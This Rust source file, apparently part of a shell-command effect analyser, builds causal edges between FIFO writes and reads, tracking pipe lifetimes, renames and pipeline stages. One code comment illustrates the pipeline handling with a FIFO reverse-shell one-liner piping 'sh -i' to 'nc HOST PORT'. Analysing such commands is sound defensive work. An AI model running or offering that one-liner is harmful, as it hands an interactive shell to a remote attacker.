use std::collections::{BTreeMap, BTreeSet};

use effinterp_proto::{
    AttrValue, Boundary, ByteSpan, CausalAssurance, CausalReason, Effect, ExecutionGraph,
    ExecutionNodeRef, ExecutionRealm, Modality, OccurrenceId, OccurrenceKind, ProvenanceNode,
    ResourceExpr,
};

use crate::resource_transfer::TransferBinding;

use super::causal_graph::{CausalGraphBuilder, causal_edge_condition};
use super::resource_transitions::{causal_branch_path, resource_transition_key};
use super::{effect_fs_path, fs_path_contains};

/// FIFO transfers pair reads and writes within one known lifetime, regardless of launch order.
#[allow(clippy::too_many_arguments)]
pub(super) fn add_fifo_transfers(
    graph: &mut CausalGraphBuilder<'_>,
    effects: &[Effect],
    execution_graph: &ExecutionGraph,
    provenance: &[ProvenanceNode],
    boundaries: &[Boundary],
    effect_nodes: &[Option<OccurrenceId>],
    transfer_bindings: &[TransferBinding],
    path_platform: effinterp_proto::PathPlatform,
) {
    // A FIFO created here transports bytes, not stored file state. Keep its
    // lifetime and rename evidence separate from lexical path transitions.
    // A path the host answered as a FIFO before this command ran transports
    // bytes the same way, so its answered identity joins the created ones.
    let observed_fifos = observed_fifo_paths(provenance);
    let mut fifo_paths: BTreeMap<String, (usize, Vec<usize>)> = BTreeMap::new();
    let mut fifo_accesses: BTreeMap<usize, Vec<(usize, Vec<usize>)>> = BTreeMap::new();
    let mut renamed_fifos = BTreeMap::new();
    let opaque_commands: Vec<_> = boundaries
        .iter()
        .filter(|boundary| {
            matches!(
                boundary.reason.as_str(),
                "unmodeled_command" | "unresolved_command" | "terminal_receiver_state"
            )
        })
        .map(|boundary| graph.provenance_span(&boundary.provenance))
        .collect();
    // Pipeline stages open their redirections and run together, so code a
    // stage runs cannot replace a FIFO its sibling stages already hold open:
    // `cat fifo | sh -i | nc HOST PORT >fifo` still joins nc's writes to
    // cat's reads. The reset waits until an effect outside the pipeline.
    let mut pipe_links: BTreeMap<u32, Vec<u32>> = BTreeMap::new();
    for (index, node) in execution_graph.nodes.iter().enumerate() {
        let streams = &node.streams;
        let piped = [
            streams
                .stdin
                .as_ref()
                .filter(|from| from.stream != effinterp_proto::ExecutionStream::Stdin),
            streams
                .stdout
                .as_ref()
                .filter(|to| to.stream == effinterp_proto::ExecutionStream::Stdin),
            streams
                .stderr
                .as_ref()
                .filter(|to| to.stream == effinterp_proto::ExecutionStream::Stdin),
        ];
        for other in piped.into_iter().flatten() {
            pipe_links
                .entry(index as u32)
                .or_default()
                .push(other.node.0);
            pipe_links
                .entry(other.node.0)
                .or_default()
                .push(index as u32);
        }
    }
    let pipeline_span = |execution: ExecutionNodeRef| -> Option<ByteSpan> {
        let mut seen = BTreeSet::from([execution.0]);
        let mut pending = vec![execution.0];
        while let Some(node) = pending.pop() {
            for next in pipe_links.get(&node).into_iter().flatten() {
                if seen.insert(*next) {
                    pending.push(*next);
                }
            }
        }
        if seen.len() < 2 {
            return None;
        }
        seen.iter()
            .filter_map(|node| execution_graph.nodes.get(*node as usize)?.source_span)
            .reduce(|a, b| ByteSpan {
                start: a.start.min(b.start),
                end: a.end.max(b.end),
            })
    };
    let mut pending_reset: Option<ByteSpan> = None;
    for (index, effect) in effects.iter().enumerate() {
        if let Some(pipeline) = pending_reset {
            let at = graph.provenance_span(&effect.provenance);
            if at.end == 0 || at.start < pipeline.start || at.end > pipeline.end {
                fifo_paths.clear();
                renamed_fifos.clear();
                pending_reset = None;
            }
        }
        if effect.operation.as_str() == "process.code_execution"
            || effect.operation.as_str() == "process.exec"
                && opaque_commands.iter().any(|span| {
                    let command = graph.provenance_span(&effect.provenance);
                    span.start < command.end && command.start < span.end
                })
        {
            match pipeline_span(effect.execution) {
                Some(pipeline) => {
                    pending_reset = Some(pending_reset.map_or(pipeline, |pending| ByteSpan {
                        start: pending.start.min(pipeline.start),
                        end: pending.end.max(pipeline.end),
                    }));
                }
                None => {
                    fifo_paths.clear();
                    renamed_fifos.clear();
                }
            }
        }
        let Some(path) = effect_fs_path(effect) else {
            if matches!(
                effect.operation.as_str(),
                "filesystem.create" | "filesystem.delete" | "filesystem.move" | "filesystem.write"
            ) {
                fifo_paths.clear();
                renamed_fifos.clear();
            }
            continue;
        };
        let Some(key) = resource_transition_key(effect, path_platform) else {
            continue;
        };
        if effect.operation.as_str() == "filesystem.delete" {
            // The recorded pairing supplies the destination; a move on the
            // same source distinguishes a rename from an unrelated deletion.
            if let Some((fifo, evidence)) = fifo_paths.get(&key)
                && effect.condition.is_none()
                && effects.iter().any(|candidate| {
                    candidate.operation.as_str() == "filesystem.move"
                        && candidate.execution == effect.execution
                        && candidate.realm == effect.realm
                        && candidate.resource == effect.resource
                        && candidate.condition.is_none()
                })
            {
                let destinations: Vec<_> = transfer_bindings
                    .iter()
                    .filter(|binding| binding.source as usize == index)
                    .collect();
                if let [binding] = destinations.as_slice() {
                    let destination = binding.destination as usize;
                    if destination > index
                        && let Some(target) = effects.get(destination)
                        && target.operation.as_str() == "filesystem.write"
                        && target.realm == effect.realm
                        && target.execution == effect.execution
                        && target.condition.is_none()
                        && effect_fs_path(target).is_some()
                        && transfer_bindings
                            .iter()
                            .filter(|binding| binding.destination as usize == destination)
                            .count()
                            == 1
                    {
                        let mut evidence = evidence.clone();
                        evidence.extend([index, destination]);
                        renamed_fifos.insert(destination, (*fifo, evidence));
                    }
                }
            }
        }
        match effect.operation.as_str() {
            "filesystem.create" | "filesystem.delete" => {
                fifo_paths.retain(|_, (_, evidence)| {
                    let latest = &effects[*evidence.last().unwrap()];
                    latest.realm != effect.realm
                        || !effect_fs_path(latest)
                            .is_some_and(|known| known == path || fs_path_contains(path, known))
                });
                if effect.operation.as_str() == "filesystem.create"
                    && effect.attributes.get("fifo") == Some(&AttrValue::Bool(true))
                    && effect.request_assurance == effinterp_proto::RequestAssurance::Exact
                    && effect.condition.is_none()
                {
                    fifo_paths.insert(key, (index, vec![index]));
                }
            }
            "filesystem.write"
                if transfer_bindings.iter().any(|binding| {
                    binding.destination as usize == index
                        && effects
                            .get(binding.source as usize)
                            .is_some_and(|source| source.operation.as_str() == "filesystem.delete")
                }) =>
            {
                fifo_paths.remove(&key);
                if let Some(identity) = renamed_fifos.remove(&index) {
                    fifo_paths.insert(key, identity);
                }
            }
            "filesystem.read" | "filesystem.write" => {
                // The observed kind describes initial state, so an access that
                // follows this command's own create or delete of the path is
                // left to the created-FIFO evidence above.
                if effect.attributes.get("metadata") != Some(&AttrValue::Bool(true))
                    && !fifo_paths.contains_key(&key)
                    && effect.realm == ExecutionRealm::Host
                    && observed_fifos.contains(path)
                {
                    fifo_paths.insert(key.clone(), (index, vec![index]));
                }
                if effect.attributes.get("metadata") != Some(&AttrValue::Bool(true))
                    && let Some((fifo, evidence)) = fifo_paths.get(&key)
                {
                    fifo_accesses
                        .entry(*fifo)
                        .or_default()
                        .push((index, evidence.clone()));
                }
            }
            _ => {}
        }
    }
    if !fifo_accesses.is_empty() {
        // An opaque process's stdout alone does not establish its bytes. Walk
        // only existing byte bindings, without promoting their assurance.
        let process_nodes: BTreeSet<_> = graph
            .nodes
            .iter()
            .filter(|node| {
                matches!(&node.occurrence,
                OccurrenceKind::ResourceInteraction { operation, .. }
                    if operation.domain() == "process")
            })
            .map(|node| node.id.clone())
            .collect();
        let mut byte_sources: BTreeSet<_> = graph
            .nodes
            .iter()
            .filter(|node| match &node.occurrence {
                OccurrenceKind::Value {
                    value: ResourceExpr::Literal { .. },
                } => true,
                OccurrenceKind::ResourceInteraction {
                    operation,
                    attributes,
                    ..
                } => {
                    matches!(
                        operation.as_str(),
                        "filesystem.read" | "network.download" | "environment.read"
                    ) && attributes.get("metadata") != Some(&AttrValue::Bool(true))
                }
                _ => false,
            })
            .map(|node| node.id.clone())
            .collect();
        let mut successors: BTreeMap<_, Vec<_>> = BTreeMap::new();
        for edge in &graph.edges {
            if edge.reason == CausalReason::ValueDependency
                && !process_nodes.contains(&edge.from)
                && !process_nodes.contains(&edge.to)
            {
                successors
                    .entry(edge.from.clone())
                    .or_default()
                    .push(edge.to.clone());
            }
        }
        for binding in transfer_bindings {
            if let (Some(from), Some(to)) = (
                effect_nodes
                    .get(binding.source as usize)
                    .and_then(Option::as_ref),
                effect_nodes
                    .get(binding.destination as usize)
                    .and_then(Option::as_ref),
            ) {
                successors.entry(from.clone()).or_default().push(to.clone());
            }
        }
        let mut pending: Vec<_> = byte_sources.iter().cloned().collect();
        while let Some(node) = pending.pop() {
            for next in successors.get(&node).into_iter().flatten() {
                if byte_sources.insert(next.clone()) {
                    pending.push(next.clone());
                }
            }
        }
        for accesses in fifo_accesses.values() {
            let writers: Vec<_> = accesses
                .iter()
                .filter(|(index, _)| effects[*index].operation.as_str() == "filesystem.write")
                .collect();
            let readers: Vec<_> = accesses
                .iter()
                .filter(|(index, _)| effects[*index].operation.as_str() == "filesystem.read")
                .collect();
            for (writer, writer_evidence) in &writers {
                for (reader, reader_evidence) in &readers {
                    if graph.edges.len() >= graph.max_edges {
                        graph.saturated_edges = true;
                        break;
                    }
                    let source = &effects[*writer];
                    let destination = &effects[*reader];
                    let writer_branches = causal_branch_path(source.condition.as_ref());
                    let reader_branches = causal_branch_path(destination.condition.as_ref());
                    if writer_branches.iter().any(|a| {
                        reader_branches
                            .iter()
                            .any(|b| a.group == b.group && a.arm != b.arm)
                    }) {
                        continue;
                    }
                    let from = effect_nodes.get(*writer).and_then(Option::as_ref);
                    let mut evidence = writer_evidence.clone();
                    evidence.extend(reader_evidence.iter().copied());
                    evidence.extend([*writer, *reader]);
                    let mut provenance: Vec<_> = evidence
                        .iter()
                        .flat_map(|index| effects[*index].provenance.iter().copied())
                        .collect();
                    provenance.sort();
                    provenance.dedup();
                    graph.add_causal_edge(
                        from,
                        effect_nodes.get(*reader).and_then(Option::as_ref),
                        CausalReason::ResourceTransfer,
                        if writers.len() == 1
                            && readers.len() == 1
                            && from.is_some_and(|node| byte_sources.contains(node))
                        {
                            CausalAssurance::Exact
                        } else {
                            CausalAssurance::Conservative
                        },
                        Modality::May,
                        causal_edge_condition(
                            source.condition.as_ref(),
                            destination.condition.as_ref(),
                        ),
                        provenance,
                    );
                }
            }
        }
    }
}

/// Paths a host answered as a FIFO, by the identity the effects carry: the
/// answered entry when it is one itself, and the followed destination when a
/// final link leads to one. Only answers this analysis already asked for are
/// read; an unanswered or refused request keeps its own boundary and
/// establishes no lifetime here.
fn observed_fifo_paths(
    provenance: &[effinterp_proto::ProvenanceNode],
) -> std::collections::BTreeSet<String> {
    use effinterp_proto::{Fact, ObservationOutcome, PathKind, ProvenanceKind};
    let mut paths = std::collections::BTreeSet::new();
    for node in provenance {
        let ProvenanceKind::HostObservation {
            outcome: ObservationOutcome::Path(fact),
            ..
        } = &node.kind
        else {
            continue;
        };
        if fact.kind == PathKind::Fifo {
            paths.insert(fact.entry.clone());
        }
        if let Fact::Known(target) = &fact.followed
            && target.kind == Fact::Known(PathKind::Fifo)
        {
            paths.insert(target.path.clone());
        }
    }
    paths
}
